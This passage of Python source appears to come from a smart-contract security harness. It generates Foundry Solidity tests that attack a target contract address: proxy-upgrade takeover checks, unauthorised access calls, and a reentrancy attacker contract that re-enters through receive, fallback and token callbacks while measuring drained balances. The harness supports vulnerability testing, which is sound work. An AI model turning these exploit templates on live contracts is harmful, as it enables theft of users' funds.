        address afterImplementation = address(uint160(uint256(afterRaw)));
        bool changed = afterRaw != beforeRaw;
        bool candidateInstalled = changed
            && afterImplementation == replacement
            && replacement.code.length > 0;

        vm.prank(ATTACKER);
        (bool routeCallSucceeded, bytes memory routeData) =
            PROXY.staticcall(abi.encodeWithSignature("lowkeyProxyMarker(bytes32)", routeChallenge));
        bool routeConfirmed = !markerWasAlreadyReachable
            && routeCallSucceeded
            && routeData.length == 32
            && abi.decode(routeData, (bytes32))
                == keccak256(abi.encodePacked("LOWKEY_PROXY_ROUTE_PROBE", routeChallenge, PROXY));

        console2.log("LOWKEY_BREAK_FAMILY", "proxy");
        console2.log("UPGRADE_CALL_SUCCESS", success);
        console2.log("IMPLEMENTATION_CHANGED", changed);
        console2.log("CANDIDATE_IMPLEMENTATION_INSTALLED", candidateInstalled);
        console2.log("DELEGATECALL_ROUTE_CONFIRMED", routeConfirmed);
        console2.log("ROUTE_MARKER_PREEXISTED", markerWasAlreadyReachable);
        console2.log("BEFORE_IMPLEMENTATION", beforeImplementation);
        console2.log("AFTER_IMPLEMENTATION", afterImplementation);
        console2.log("RETURNDATA_LENGTH", returndata.length);
        if (!success) console2.logBytes(returndata);
        console2.log("LOWKEY_BREAK", success && candidateInstalled && routeConfirmed);
    }}
}}
"""


def _render_access_test(target: Target, signature: str, calldata: str, value: str, break_on_success: bool = True):
    target_lit = f"address(uint160(0x00{target.address[2:].lower()}))"
    value_lit = "0" if value in {"0", "0wei"} else "1"
    return _render_common_header() + f"""
contract LowkeyBreakAccess is Test {{
    address constant TARGET = {target_lit};
    address constant ATTACKER = address(uint160(0x00BEEF000000000000000000000000000000000042));

    function test_break_access() public {{
        bytes memory data = LowkeyABIPatch.replaceAddress(
            hex"{calldata[2:]}", address(uint160(0x00{ABI_ADDRESS_SENTINEL[2:]})), ATTACKER
        );
        vm.deal(ATTACKER, 100 ether);

        vm.prank(ATTACKER);
        (bool success, bytes memory returndata) = TARGET.call{{value: {value_lit}}}(data);

        console2.log("LOWKEY_BREAK_FAMILY", "access");
        console2.log("SUCCESS", success);
        console2.log("RETURNDATA_LENGTH", returndata.length);
        console2.log("LOWKEY_BREAK", {str(break_on_success).lower()} && success);
    }}
}}
"""


def _render_boundary_test(target: Target, signature: str, call_zero: str, call_max: str, value: str):
    target_lit = f"address(uint160(0x00{target.address[2:].lower()}))"
    value_lit = "0" if value in {"0", "0wei"} else "1"
    return _render_common_header() + f"""
contract LowkeyBreakBoundary is Test {{
    address constant TARGET = {target_lit};
    address constant ATTACKER = address(uint160(0x00BEEF000000000000000000000000000000000042));

    function test_break_boundary() public {{
        vm.deal(ATTACKER, 100 ether);
        bytes memory zeroData = hex"{call_zero[2:]}";
        bytes memory maxData = LowkeyABIPatch.replaceAddress(
            hex"{call_max[2:]}", address(uint160(0x00{ABI_ADDRESS_SENTINEL[2:]})), ATTACKER
        );

        vm.prank(ATTACKER);
        (bool zeroSuccess, ) = TARGET.call{{value: {value_lit}}}(zeroData);

        vm.prank(ATTACKER);
        (bool maxSuccess, ) = TARGET.call{{value: {value_lit}}}(maxData);

        console2.log("LOWKEY_BREAK_FAMILY", "boundary");
        console2.log("ZERO_SUCCESS", zeroSuccess);
        console2.log("MAX_SUCCESS", maxSuccess);

        // A successful edge call is a lead; Lowkey only turns it into BREAK when
        // the call also produces an observable value/state condition outside its
        // normal entitlement.
        console2.log("LOWKEY_BREAK", false);
    }}
}}
"""


def _render_time_test(target: Target, signature: str, calldata: str, value: str):
    target_lit = f"address(uint160(0x00{target.address[2:].lower()}))"
    value_lit = "0" if value in {"0", "0wei"} else "1"
    return _render_common_header() + f"""
contract LowkeyBreakTime is Test {{
    address constant TARGET = {target_lit};
    address constant ATTACKER = address(uint160(0x00BEEF000000000000000000000000000000000042));

    function test_time_dependence() public {{
        bytes memory data = LowkeyABIPatch.replaceAddress(
            hex"{calldata[2:]}", address(uint160(0x00{ABI_ADDRESS_SENTINEL[2:]})), ATTACKER
        );
        vm.deal(ATTACKER, 100 ether);

        vm.warp(100000);
        vm.roll(block.number + 1);
        bytes32 firstPriorBlockHash = blockhash(block.number - 1);
        vm.prank(ATTACKER);
        (bool first, bytes memory a) = TARGET.call{{value: {value_lit}}}(data);

        vm.warp(200000);
        vm.roll(block.number + 1);
        bytes32 secondPriorBlockHash = blockhash(block.number - 1);
        vm.prank(ATTACKER);
        (bool second, bytes memory b) = TARGET.call{{value: {value_lit}}}(data);

        console2.log("LOWKEY_BREAK_FAMILY", "time");
        console2.log("FIRST_SUCCESS", first);
        console2.log("SECOND_SUCCESS", second);
        console2.log("BLOCK_NUMBER", block.number);
        console2.log("BLOCKHASH_CHANGED", firstPriorBlockHash != secondPriorBlockHash);
        console2.log("RETURN_DATA_CHANGED", keccak256(a) != keccak256(b));
        console2.log("LOWKEY_BREAK", false);
    }}
}}
"""


def _basic_solidity_expr(ptype: str, value: str) -> str:
    """Render a scalar ABI sample as a Solidity expression."""
    raw = str(value)
    lower = ptype.lower().strip()
    if lower.endswith("[]"):
        base = lower[:-2]
        if raw.strip() == "[]": return f"new {base}[](0)"
        raise ValueError(f"array ABI type '{ptype}' must be materialized as a memory variable")
    if re.fullmatch(r".+\[[0-9]+\]", lower):
        raise ValueError(f"fixed array ABI type '{ptype}' must be materialized as a memory variable")
    if lower == "address": return f"address({raw})"
    if lower == "bool":
        if raw.lower() not in {"true", "false"}: raise ValueError(f"invalid bool sample '{raw}'")
        return raw.lower()
    if lower == "string":
        import json as _json
        return _json.dumps(raw)
    if lower == "bytes":
        hex_value = raw[2:] if raw.startswith("0x") else ""
        if len(hex_value) % 2 or not re.fullmatch(r"[0-9a-fA-F]*", hex_value):
            raise ValueError(f"invalid dynamic bytes sample '{raw}'")
        return f'hex"{hex_value}"'
    if re.fullmatch(r"bytes([1-9]|[12][0-9]|3[0-2])", lower):
        width = int(lower[5:])
        hex_value = raw[2:] if raw.startswith("0x") else raw
        if len(hex_value) != width * 2 or not re.fullmatch(r"[0-9a-fA-F]+", hex_value):
            raise ValueError(f"invalid {ptype} sample '{raw}'")
        return f'hex"{hex_value}"'
    if re.fullmatch(r"(?:u?int)(8|16|24|32|40|48|56|64|72|80|88|96|104|112|120|128|136|144|152|160|168|176|184|192|200|208|216|224|232|240|248|256)?", lower):
        return raw
    if lower.startswith(("tuple", "(")):
        raise ValueError(f"tuple/struct argument '{ptype}' requires a protocol-specific generator")
    raise ValueError(f"complex ABI type '{ptype}' needs a specialized attack generator")


def _find_setup_function(functions: list[dict[str, Any]]) -> dict[str, Any] | None:
    """Find a setup candidate; optional AI can rank only ABI-proven candidates."""
    candidates = []
    rejected = []
    for item in functions:
        if not isinstance(item, dict) or not SETUP_RE.search(str(item.get("name") or "")):
            continue
        if str(item.get("stateMutability") or "").lower() not in {"payable", "nonpayable"}:
            continue
        try:
            _setup_argument_samples(item.get("inputs") or [])
        except ValueError as exc:
            rejected.append(f"{_format_signature(item)}: {exc}")
            continue
        candidate = dict(item)
        candidate["signature"] = _format_signature(item)
        candidates.append(candidate)
    if not candidates:
        if rejected:
            raise ValueError("No generic setup candidate has a supported ABI: " + "; ".join(rejected[:3]))
        return None
    candidates.sort(key=lambda item: (len(item.get("inputs") or []), _format_signature(item)))

    # AI can rank only functions already present in the ABI. It cannot add a
    # function, infer a selector, invent argument values, execute a call, or
    # change the verdict. Disabled/unavailable AI keeps deterministic ordering.
    decision = rank_setup_candidates(candidates)
    selected_signature = decision.get("selected_signature")
    selected = next(
        (item for item in candidates if item.get("signature") == selected_signature),
        None,
    )
    chosen = dict(selected or candidates[0])
    chosen["_lowkey_setup_reasoning"] = {
        "mode": decision.get("mode", "deterministic"),
        "reason": decision.get("reason", "deterministic candidate ordering"),
        "candidate_count": len(candidates),
        **({"provider": decision["provider"]} if decision.get("provider") else {}),
        **({"model": decision["model"]} if decision.get("model") else {}),
        **({"candidate_sha256": decision["candidate_sha256"]} if decision.get("candidate_sha256") else {}),
    }
    return chosen

def _find_setup_signature(functions: list[dict[str, Any]]) -> str | None:
    item = _find_setup_function(functions)
    return _format_signature(item) if item else None


def _find_entitlement_getter_signature(functions: list[dict[str, Any]]) -> str | None:
    """Find an address-keyed uint view that can expose an attacker's entitlement."""
    candidates: list[tuple[int, str]] = []
    preferred = re.compile(r"(?i)(^|_)(balances?|credit|amount|entitlement|debt|shares?|position)(_|$)")
    widths = {"uint8", "uint16", "uint32", "uint64", "uint96", "uint128", "uint256"}
    for item in functions:
        if not isinstance(item, dict):
            continue
        if str(item.get("stateMutability") or "").lower() not in {"view", "pure"}:
            continue
        inputs = item.get("inputs") or []
        outputs = item.get("outputs") or []
        if len(inputs) != 1 or len(outputs) != 1:
            continue
        if str(inputs[0].get("type") or "").lower() != "address":
            continue
        if str(outputs[0].get("type") or "").lower() not in widths:
            continue
        name = str(item.get("name") or "")
        score = 100
        if name.lower() == "balances":
            score -= 60
        elif name.lower() == "balance":
            score -= 50
        elif preferred.search(name):
            score -= 25
        candidates.append((score, _format_signature(item)))
    if not candidates:
        return None
    candidates.sort(key=lambda value: (value[0], value[1]))
    return candidates[0][1]

def _render_reentrancy_test(
    target: Target,
    fn: dict[str, Any],
    signature: str,
    values: list[str],
    depth: int,
    setup_signature: str | None = None,
    seed_fund: str | None = None,
    entitlement_signature: str | None = None,
    setup_params: list[dict[str, Any]] | None = None,
    setup_payable: bool | None = None,
    asset_signature: str | None = None,
    payload_calldata: str | None = None,
    setup_calldata: str | None = None,
):
    target_lit = f"address(uint160(0x00{target.address[2:].lower()}))"
    params = list(fn.get("inputs") or [])
    if payload_calldata:
        argument_declarations, encoded_args = "", []
    else:
        argument_declarations, encoded_args = _solidity_argument_declarations(
            params, values, "target", address_expression="address(hostile)"
        )
    setup_params = list(setup_params) if setup_params is not None else []
    if setup_calldata:
        setup_declarations, setup_call = "", (
            f'LowkeyABIPatch.replaceAddress(hex"{setup_calldata[2:]}", '
            f'address(uint160(0x00{ABI_ADDRESS_SENTINEL[2:]})), address(hostile))'
        )
    else:
        setup_values = _setup_argument_samples(setup_params) if setup_signature else []
        setup_declarations, setup_expressions = _solidity_argument_declarations(
            setup_params, setup_values, "setup", address_expression="address(hostile)",
            uint_expression="tokenFundingAmount" if asset_signature else "1",
        ) if setup_signature else ("", [])
        setup_suffix = ", " + ", ".join(setup_expressions) if setup_expressions else ""
        setup_call = f'abi.encodeWithSignature("{setup_signature}"{setup_suffix})' if setup_signature else ""
    payable_setup = True if setup_payable is None else setup_payable
    setup_value = "0" if asset_signature else (_solidity_amount_literal(seed_fund) if seed_fund and payable_setup else ("2 wei" if setup_signature and payable_setup else "0"))
    asset_discovery = """
        address assetToken = address(0);
        bool assetReadOk = false;
        bool assetDecimalsVerified = false;
        uint256 assetDecimals = 0;
        string memory assetDecimalsSource = "not_applicable";
        uint256 tokenFundingAmount = 1;
        bool tokenApprovalAttempted = false;
        bool tokenApprovalSuccess = false;
"""
    if asset_signature:
        asset_discovery = f"""
        address assetToken = address(0);
        bool assetReadOk = false;
        bool assetDecimalsVerified = false;
        uint256 assetDecimals = 18;
        string memory assetDecimalsSource = "fallback_18_unverified";
        uint256 tokenFundingAmount = 1e18;
        bool tokenApprovalAttempted = false;
        bool tokenApprovalSuccess = false;
        {{
            (bool assetOk, bytes memory assetData) = TARGET.staticcall(
                abi.encodeWithSignature("{asset_signature}")
            );
            assetReadOk = assetOk && assetData.length >= 32;
            if (assetReadOk) {{
                assetToken = abi.decode(assetData, (address));
                assetReadOk = assetToken != address(0) && assetToken.code.length > 0;
                if (!assetReadOk) assetDecimalsSource = "asset_unavailable_fallback_18";
            }}
        }}
        if (assetReadOk) {{
            (bool decimalsOk, bytes memory decimalsData) = assetToken.staticcall(
                abi.encodeWithSignature("decimals()")
            );
            if (decimalsOk && decimalsData.length == 32) {{
                uint256 reportedDecimals = abi.decode(decimalsData, (uint256));
                if (reportedDecimals <= 77) {{
                    assetDecimals = reportedDecimals;
                    assetDecimalsVerified = true;
                    assetDecimalsSource = "erc20.decimals()";
                    tokenFundingAmount = 10 ** assetDecimals;
                }}
            }}
            deal(assetToken, address(hostile), tokenFundingAmount);
            tokenApprovalAttempted = true;
            tokenApprovalSuccess = hostile.safeApproveToken(assetToken, TARGET, type(uint256).max);
        }}
"""
    payload_expr = (
        f'LowkeyABIPatch.replaceAddress(hex"{payload_calldata[2:]}", '
        f'address(uint160(0x00{ABI_ADDRESS_SENTINEL[2:]})), address(hostile))' if payload_calldata else (
            f'abi.encodeWithSignature("{signature}", {", ".join(encoded_args)})'
            if encoded_args else f'abi.encodeWithSignature("{signature}")'
        )
    )
    setup_block = """        uint256 targetBalanceBeforeFunding = TARGET.balance;
"""
    if seed_fund:
        seed_amount = _solidity_amount_literal(seed_fund)
        setup_block += f'        vm.deal(TARGET, {seed_amount});\n'
    setup_block += """        uint256 targetBalanceBeforeSetup = TARGET.balance;
"""
    if setup_signature:
        setup_block += f"""
        vm.deal(address(hostile), ({setup_value}) + 1 wei);
{setup_declarations}
        bytes memory setupData = {setup_call};
        (bool seeded, ) = address(hostile).call{{value: {setup_value}}}(
            abi.encodeWithSignature("seed(bytes)", setupData)
        );
        console2.log("SETUP_WRAPPER_SUCCESS", seeded);
        console2.log("SETUP_VALUE_WEI", uint256({setup_value}));
"""
    else:
        setup_block += "        vm.deal(address(hostile), 1 wei);\n"
    setup_block += """        uint256 targetBalanceAfterSetup = TARGET.balance;
"""
    if entitlement_signature:
        setup_block += f"""
        (bool entitlementSetupOk, bytes memory entitlementSetupData) = TARGET.staticcall(
            abi.encodeWithSignature("{entitlement_signature}", address(hostile))
        );
        uint256 entitlementAfterSetup = 0;
        if (entitlementSetupOk && entitlementSetupData.length >= 32) {{
            entitlementAfterSetup = abi.decode(entitlementSetupData, (uint256));
        }}
        console2.log("ENTITLEMENT_SETUP_READ_OK", entitlementSetupOk);
        console2.log("ENTITLEMENT_AFTER_SETUP", entitlementAfterSetup);
"""

    entitlement_before_attack_block = ""
    entitlement_after_attack_block = ""
    if entitlement_signature:
        entitlement_before_attack_block = f"""
        {{
            (bool ok, bytes memory data) = TARGET.staticcall(
                abi.encodeWithSignature("{entitlement_signature}", address(hostile))
            );
            entitlementBeforeAttackOk = ok && data.length >= 32;
            if (entitlementBeforeAttackOk) {{
                entitlementBeforeAttack = abi.decode(data, (uint256));
            }}
        }}
"""
        entitlement_after_attack_block = f"""
        {{
            (bool ok, bytes memory data) = TARGET.staticcall(
                abi.encodeWithSignature("{entitlement_signature}", address(hostile))
            );
            if (ok && data.length >= 32) {{
                entitlementAfterAttack = abi.decode(data, (uint256));
            }}
        }}
"""

    return _render_common_header() + f"""
interface IERC20Lowkey {{
    function balanceOf(address account) external view returns (uint256);
}}

contract LowkeyBreakReentrant {{
    address public immutable target;
    bytes public payload;
    uint256 public attempts;
    uint256 public successes;
    bool public lastSeedSuccess;
    bool public lastAttackSuccess;
    bytes public lastSeedReturndata;
    bytes public lastAttackReturndata;

    constructor(address _target) {{
        target = _target;
    }}

    function setPayload(bytes calldata _payload) external {{
        payload = _payload;
    }}

    function _lowkeyApproveCall(address token, address spender, uint256 amount)
        private returns (bool)
    {{
        (bool ok, bytes memory data) = token.call(
            abi.encodeWithSignature("approve(address,uint256)", spender, amount)
        );
        if (!ok) return false;
        if (data.length == 0) return true;
        if (data.length != 32) return false;
        uint256 returned = abi.decode(data, (uint256));
        return returned == 1;
    }}

    function safeApproveToken(address token, address spender, uint256 amount) external returns (bool) {{
        if (_lowkeyApproveCall(token, spender, amount)) return true;
        if (!_lowkeyApproveCall(token, spender, 0)) return false;
        return _lowkeyApproveCall(token, spender, amount);
    }}

    function registerERC777() external returns (bool) {{
        address registry = 0x1820a4B7618BdE71Dce8cdc73aAB6C95905faD24;
        if (registry.code.length == 0) return false;
        (bool ok, bytes memory result) = registry.call(abi.encodeWithSignature(
            "setInterfaceImplementer(address,bytes32,address)",
            address(this), keccak256("ERC777TokensRecipient"), address(this)
        ));
        return ok && result.length == 0;
    }}

    function canImplementInterfaceForAddress(bytes32 interfaceHash, address account)
        external view returns (bytes32)
    {{
        if (account == address(this) && interfaceHash == keccak256("ERC777TokensRecipient")) {{
            return keccak256("ERC1820_ACCEPT_MAGIC");
        }}
        return bytes32(0);
    }}

    function tokensReceived(address, address, address, uint256, bytes calldata, bytes calldata) external {{
        _reenter();
    }}

    function onERC1155Received(address, address, uint256, uint256, bytes calldata)
        external returns (bytes4)
    {{
        _reenter();
        return this.onERC1155Received.selector;
    }}

    function onERC1155BatchReceived(address, address, uint256[] calldata, uint256[] calldata, bytes calldata)
        external returns (bytes4)
    {{
        _reenter();
        return this.onERC1155BatchReceived.selector;
    }}

    function onERC721Received(address, address, uint256, bytes calldata)
        external returns (bytes4)
    {{
        _reenter();
        return this.onERC721Received.selector;
    }}

    function supportsInterface(bytes4 interfaceId) external pure returns (bool) {{
        return interfaceId == 0x01ffc9a7 || interfaceId == 0x4e2312e0;
    }}

    function seed(bytes calldata data) external payable {{
        (bool ok, bytes memory returndata) = target.call{{value: msg.value}}(data);
        lastSeedSuccess = ok;
        lastSeedReturndata = returndata;
        emit TargetCall("SEED", ok, returndata);
    }}

    function attack() external payable {{
        (bool ok, bytes memory returndata) = target.call{{value: msg.value}}(payload);
        lastAttackSuccess = ok;
        lastAttackReturndata = returndata;
        emit TargetCall("OUTER", ok, returndata);
    }}

    event TargetCall(string phase, bool success, bytes returndata);

    receive() external payable {{
        _reenter();
    }}

    fallback() external payable {{
        _reenter();
    }}

    function _reenter() internal {{
        if (payload.length == 0 || attempts >= {max(1, depth)}) return;
        attempts++;
        (bool ok, ) = target.call(payload);
        if (ok) successes++;
    }}
}}

contract LowkeyBreakReentrancy is Test {{
    address constant TARGET = {target_lit};

    function test_break_reentrancy() public {{
        LowkeyBreakReentrant hostile = new LowkeyBreakReentrant(TARGET);
        bytes memory payload = {payload_expr};
        hostile.setPayload(payload);
        bool erc777ReceiverRegistered = hostile.registerERC777();
        console2.log("ERC777_RECEIVER_REGISTERED", erc777ReceiverRegistered);
{asset_discovery}
{argument_declarations}
{setup_block}
        uint256 attackerTokenBefore = assetReadOk ? IERC20Lowkey(assetToken).balanceOf(address(hostile)) : 0;
        uint256 targetTokenBefore = assetReadOk ? IERC20Lowkey(assetToken).balanceOf(TARGET) : 0;
        uint256 beforeHostile = address(hostile).balance;
        uint256 beforeTarget = TARGET.balance;
        uint256 entitlementBeforeAttack = 0;
        bool entitlementBeforeAttackOk = false;

{entitlement_before_attack_block}

        (bool outer, ) = address(hostile).call{{value: 1 wei}}(
            abi.encodeWithSignature("attack()")
        );

        uint256 afterHostile = address(hostile).balance;
        uint256 afterTarget = TARGET.balance;
        uint256 entitlementAfterAttack = 0;
{entitlement_after_attack_block}

        uint256 outerInput = 1 wei;
        uint256 received = afterHostile > beforeHostile + outerInput
            ? afterHostile - beforeHostile - outerInput
            : 0;
        uint256 targetLoss = beforeTarget > afterTarget ? beforeTarget - afterTarget : 0;
        uint256 attackerTokenAfter = assetReadOk ? IERC20Lowkey(assetToken).balanceOf(address(hostile)) : 0;
        uint256 targetTokenAfter = assetReadOk ? IERC20Lowkey(assetToken).balanceOf(TARGET) : 0;
        uint256 tokenReceived = attackerTokenAfter > attackerTokenBefore
            ? attackerTokenAfter - attackerTokenBefore : 0;
        uint256 targetTokenLoss = targetTokenBefore > targetTokenAfter
            ? targetTokenBefore - targetTokenAfter : 0;

        console2.log("ASSET_GETTER_DISCOVERED", {str(bool(asset_signature)).lower()});
        console2.log("ASSET_TRACKING_AVAILABLE", assetReadOk);
        console2.log("TOKEN_APPROVAL_ATTEMPTED", tokenApprovalAttempted);
        console2.log("TOKEN_APPROVAL_SUCCESS", tokenApprovalSuccess);
        console2.log("SETUP_FUNCTION_DISCOVERED", {str(bool(setup_signature)).lower()});
        console2.log("ASSET_DECIMALS_VERIFIED", assetDecimalsVerified);
        console2.log("ASSET_DECIMALS_FALLBACK_18", assetReadOk && !assetDecimalsVerified);
        console2.log("ASSET_DECIMALS_SOURCE", assetDecimalsSource);
        console2.log("ASSET_DECIMALS", assetDecimals);
        console2.log("ASSET_DECIMALS_SCALE", 10 ** assetDecimals);
        console2.log("TOKEN_FUNDING_AMOUNT", tokenFundingAmount);
        console2.log("ATTACKER_TOKEN_RECEIVED", tokenReceived);
        console2.log("TARGET_TOKEN_LOSS", targetTokenLoss);
        console2.log("LOWKEY_BREAK_FAMILY", "reentrancy");
        console2.log("HOSTILE_WRAPPER_SUCCESS", outer);
        console2.log("TARGET_SETUP_SUCCESS", hostile.lastSeedSuccess());
        console2.log("TARGET_SETUP_RETURNDATA_LENGTH", hostile.lastSeedReturndata().length);
        console2.log("TARGET_BALANCE_BEFORE_FUNDING", targetBalanceBeforeFunding);
        console2.log("TARGET_BALANCE_BEFORE_SETUP", targetBalanceBeforeSetup);
        console2.log("TARGET_BALANCE_AFTER_SETUP", targetBalanceAfterSetup);
        console2.logBytes(hostile.lastSeedReturndata());
        console2.log("TARGET_OUTER_SUCCESS", hostile.lastAttackSuccess());
        console2.log("TARGET_OUTER_RETURNDATA_LENGTH", hostile.lastAttackReturndata().length);
        console2.logBytes(hostile.lastAttackReturndata());
        console2.log("TARGET_REJECTED_ATTACK", !hostile.lastAttackSuccess());
        console2.log("TARGET_REVERT_DATA_PRESENT", hostile.lastAttackReturndata().length > 0);
        console2.log("REENTRY_REACHED", hostile.attempts() > 0);
        console2.log("TARGET_CODE_LENGTH", TARGET.code.length);
        console2.log("TARGET_BALANCE_AFTER_SETUP", TARGET.balance);
        console2.log("REENTRY_ATTEMPTS", hostile.attempts());
        console2.log("REENTRY_SUCCESSES", hostile.successes());
        console2.log("ATTACKER_WITHDRAW_RECEIVED", received);
        console2.log("ENTITLEMENT_BEFORE_ATTACK", entitlementBeforeAttack);
        console2.log("ENTITLEMENT_BEFORE_ATTACK_READ_OK", entitlementBeforeAttackOk);
        console2.log("ENTITLEMENT_AFTER_ATTACK", entitlementAfterAttack);
        console2.log("TARGET_LOSS", targetLoss);

        bool exceededEntitlement = entitlementBeforeAttackOk
            && !assetReadOk
            && hostile.successes() > 0
            && received > entitlementBeforeAttack;
        bool genericValueBreak = !entitlementBeforeAttackOk
            && hostile.successes() > 0
            && received > 1 wei
            && targetLoss > 1 wei;
        bool exceededTokenEntitlement = assetReadOk
            && assetDecimalsVerified
            && entitlementBeforeAttackOk
            && hostile.successes() > 0
            && tokenReceived > entitlementBeforeAttack;
        bool genericTokenBreak = assetReadOk
            && assetDecimalsVerified
            && hostile.successes() > 0
            && tokenReceived > 1
            && targetTokenLoss > 1;

        if (exceededEntitlement || genericValueBreak || exceededTokenEntitlement || genericTokenBreak) {{
            console2.log("LOWKEY_BREAK", true);
        }} else {{
            console2.log("LOWKEY_BREAK", false);
        }}
    }}
}}
"""

def _extract_console_bytes(text_output: str, marker: str) -> str | None:
    """Extract raw hex telemetry whether Forge prints it beside or below its marker."""
    lines = str(text_output or "").splitlines()
    for index, line in enumerate(lines):
        marker_at = line.find(marker)
        if marker_at < 0:
            continue
        # console2.log(string, bytes) renders both values on one line, while
        # console2.log(string) followed by console2.logBytes emits a separate line.
        inline = line[marker_at + len(marker):].strip()
        inline_match = re.match(r"^(0x[0-9a-fA-F]*)$", inline)
        if inline_match:
            return inline_match.group(1)
        for candidate in lines[index + 1:index + 5]:
            value = candidate.strip()
            if re.fullmatch(r"0x[0-9a-fA-F]*", value):
                return value
    return None


def _read_telemetry_bool(text_output: str, marker: str) -> bool | None:
    match = re.search(
        rf"{re.escape(marker)}\s+(true|false)",
        str(text_output or ""),
        flags=re.I,
    )
    if not match:
        return None
    return match.group(1).lower() == "true"


def _read_telemetry_uint(text_output: str, marker: str) -> int | None:
    match = re.search(
        rf"{re.escape(marker)}\s+(\d+)",
        str(text_output or ""),
        flags=re.I,
    )
    return int(match.group(1)) if match else None


def _keccak_f1600(state):
    """Apply the 24-round Keccak-f[1600] permutation to 25 little-endian lanes."""
    rotations = (
        0, 1, 62, 28, 27,
        36, 44, 6, 55, 20,
        3, 10, 43, 25, 39,
        41, 45, 15, 21, 8,
        18, 2, 61, 56, 14,
    )
    round_constants = (
        0x0000000000000001, 0x0000000000008082,
        0x800000000000808A, 0x8000000080008000,
        0x000000000000808B, 0x0000000080000001,
        0x8000000080008081, 0x8000000000008009,
        0x000000000000008A, 0x0000000000000088,
        0x0000000080008009, 0x000000008000000A,
        0x000000008000808B, 0x800000000000008B,
        0x8000000000008089, 0x8000000000008003,
        0x8000000000008002, 0x8000000000000080,
        0x000000000000800A, 0x800000008000000A,
        0x8000000080008081, 0x8000000000008080,
        0x0000000080000001, 0x8000000080008008,
    )
    mask = (1 << 64) - 1
    for constant in round_constants:
        # Theta.
        columns = [state[x] ^ state[x + 5] ^ state[x + 10] ^ state[x + 15] ^ state[x + 20] for x in range(5)]
        delta = [columns[(x - 1) % 5] ^ (((columns[(x + 1) % 5] << 1) | (columns[(x + 1) % 5] >> 63)) & mask) for x in range(5)]
        for y in range(5):
            for x in range(5):
                state[x + 5 * y] ^= delta[x]

        # Rho and Pi. Coordinates use x + 5*y lane indexing.
        rotated = [0] * 25
        for y in range(5):
            for x in range(5):
                lane = state[x + 5 * y]
                shift = rotations[x + 5 * y]
                if shift:
                    lane = ((lane << shift) | (lane >> (64 - shift))) & mask
                rotated[y + 5 * ((2 * x + 3 * y) % 5)] = lane

        # Chi.
        for y in range(5):
            row = rotated[5 * y:5 * y + 5]
            for x in range(5):
                state[x + 5 * y] = row[x] ^ ((~row[(x + 1) % 5]) & row[(x + 2) % 5])
                state[x + 5 * y] &= mask

        # Iota.
        state[0] ^= constant

def _keccak256_fallback(data: bytes) -> bytes:
    """Dependency-free Ethereum Keccak-256 (rate 1088, legacy 0x01 padding)."""
    if not isinstance(data, bytes):
        raise TypeError("Keccak input must be bytes")
    rate = 136
    padded = bytearray(data)
    padded.append(0x01)  # Ethereum Keccak domain suffix, not SHA3's 0x06.
    padded.extend(b"\x00" * ((rate - (len(padded) % rate) - 1) % rate))
    padded.append(0x80)
    state = [0] * 25
    for offset in range(0, len(padded), rate):
        block = padded[offset:offset + rate]
        for lane_index in range(rate // 8):
            state[lane_index] ^= int.from_bytes(block[lane_index * 8:lane_index * 8 + 8], "little")
        _keccak_f1600(state)
    digest = b"".join(lane.to_bytes(8, "little") for lane in state[:rate // 8])[:32]
    if len(digest) != 32:
        raise RuntimeError("Keccak-256 fallback produced an invalid digest length")
    return digest

def _keccak256(data: bytes) -> bytes:
    """Ethereum Keccak-256; optional native providers fall back to pure Python.

    NIST SHA3-256 is deliberately never used because its domain padding differs.
    """
    if not isinstance(data, bytes):
        raise TypeError("Keccak input must be bytes")
    try:
        from Crypto.Hash import keccak
        digest = keccak.new(digest_bits=256)
        digest.update(data)
        value = digest.digest()
        if isinstance(value, bytes) and len(value) == 32:
            return value
    except Exception:
        pass
    try:
        from eth_hash.auto import keccak
        value = keccak(data)
        if isinstance(value, (bytes, bytearray)) and len(value) == 32:
            return bytes(value)
    except Exception:
        pass
    return _keccak256_fallback(data)


def _canonical_abi_type(item: dict[str, Any]) -> str:
    type_name = str(item.get("type") or "")
    if not type_name.startswith("tuple"):
        return type_name
    suffix = type_name[len("tuple"):]
    components = item.get("components") or []
    inner = ",".join(_canonical_abi_type(component) for component in components)
    return f"({inner}){suffix}"


def _error_signature(item: dict[str, Any]) -> str | None:
    name = str(item.get("name") or "")
    if not name:
        return None
    return f"{name}({','.join(_canonical_abi_type(x) for x in (item.get('inputs') or []))})"


def _selector_for_signature(host, signature: str) -> str | None:
    """Resolve an ABI selector using Python Keccak or Foundry's cast as a fallback."""
    digest = _keccak256(signature.encode())
    if digest is not None:
        return digest[:4].hex()

    try:
        cast = host.tool_path("cast") if hasattr(host, "tool_path") else "cast"
        completed = subprocess.run(
            [str(cast), "sig", signature],
            capture_output=True,
            text=True,
            timeout=5,
            check=False,
        )
        match = re.search(r"0x([0-9a-fA-F]{8})", completed.stdout or "")
        if match:
            return match.group(1).lower()
    except Exception:
        pass
    return None


def _decode_revert_data(host, config, target: Target, raw_hex: str | None) -> str | None:
    """Decode standard/custom ABI errors without assuming a specific protocol."""
    if not raw_hex or raw_hex == "0x":
        return None
    try:
        raw = bytes.fromhex(raw_hex[2:])
    except ValueError:
        return None
    if len(raw) < 4:
        return f"raw revert ({len(raw)} bytes): {raw_hex}"

    selector = raw[:4].hex()
    payload = raw[4:]

    # Solidity's standard revert formats.
    if selector == "08c379a0":
        try:
            if len(payload) >= 64:
                offset = int.from_bytes(payload[:32], "big")
                if offset + 32 <= len(payload):
                    length = int.from_bytes(payload[offset:offset + 32], "big")
                    start = offset + 32
                    end = min(start + length, len(payload))
                    message = payload[start:end].decode("utf-8", errors="replace")
                    return f"Error(string): {message}"
        except Exception:
            pass
        return "Error(string) [malformed payload]"
    if selector == "4e487b71":
        code = int.from_bytes(payload[:32], "big") if len(payload) >= 32 else None
        return f"Panic({code})" if code is not None else "Panic(uint256) [malformed payload]"

    abi = []
    try:
        probe_cfg = dict(config or {})
        probe_cfg["target"] = target.address
        abi = _abi_for(host, probe_cfg, target.address)
    except Exception:
        abi = []

    for item in abi:
        if not isinstance(item, dict) or item.get("type") != "error":
            continue
        expected = None
        item_selector = item.get("selector")
        if isinstance(item_selector, str) and re.fullmatch(r"0x[0-9a-fA-F]{8}", item_selector):
            expected = item_selector[2:].lower()
        else:
            signature = _error_signature(item)
            expected = _selector_for_signature(host, signature) if signature else None
        if expected != selector:
            continue

        signature = _error_signature(item) or str(item.get("name") or "custom error")
        # eth_abi is optional. The error name/selector remains useful even when
        # a deployment uses complex tuple/custom types that aren't installed here.
        inputs = item.get("inputs") or []
        if inputs:
            try:
                from eth_abi import decode
                values = decode(
